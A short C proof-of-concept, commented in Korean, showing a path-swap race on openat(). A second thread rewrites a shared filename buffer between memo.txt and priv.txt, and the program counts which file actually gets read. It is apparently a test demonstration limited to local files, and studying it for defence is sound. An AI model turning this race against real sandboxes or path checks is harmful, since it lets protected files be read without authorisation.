// 경로 바꿔치기: 한 스레드가 openat() 을 부르는 동안 다른 스레드가 같은 버퍼의 이름을 바꾼다
// 시험용 파일 memo.txt 와 priv.txt 만 쓴다
#include <fcntl.h>
#include <pthread.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/syscall.h>
#include <unistd.h>

static char path[32] __attribute__((aligned(32))) = "/t/memo.txt";   // 이름은 3번째 글자부터
static volatile int stop;

static void put(const char *four) { uint32_t v; memcpy(&v, four, 4); __atomic_store_n((uint32_t *)(path + 3), v, __ATOMIC_SEQ_CST); }

static void *flip(void *arg)
{
    while (!stop) { put("priv"); put("memo"); }
    return NULL;
}

int main(int argc, char **argv)
{
    int n = atoi(argv[1]), attack = argc > 2, memo = 0, priv = 0;
    pthread_t t;

    if (attack) pthread_create(&t, NULL, flip, NULL);
    for (int i = 0; i < n; i++) {
        char c = 0;
        int fd = syscall(SYS_openat, AT_FDCWD, path, O_RDONLY);
        if (fd < 0) continue;
        if (read(fd, &c, 1) == 1) c == 'm' ? memo++ : priv++;
        close(fd);
    }
    stop = 1;
    if (attack) pthread_join(t, NULL);
    printf("앱이 실제로 읽은 내용: memo %d번, priv %d번\n", memo, priv);
    return 0;
}
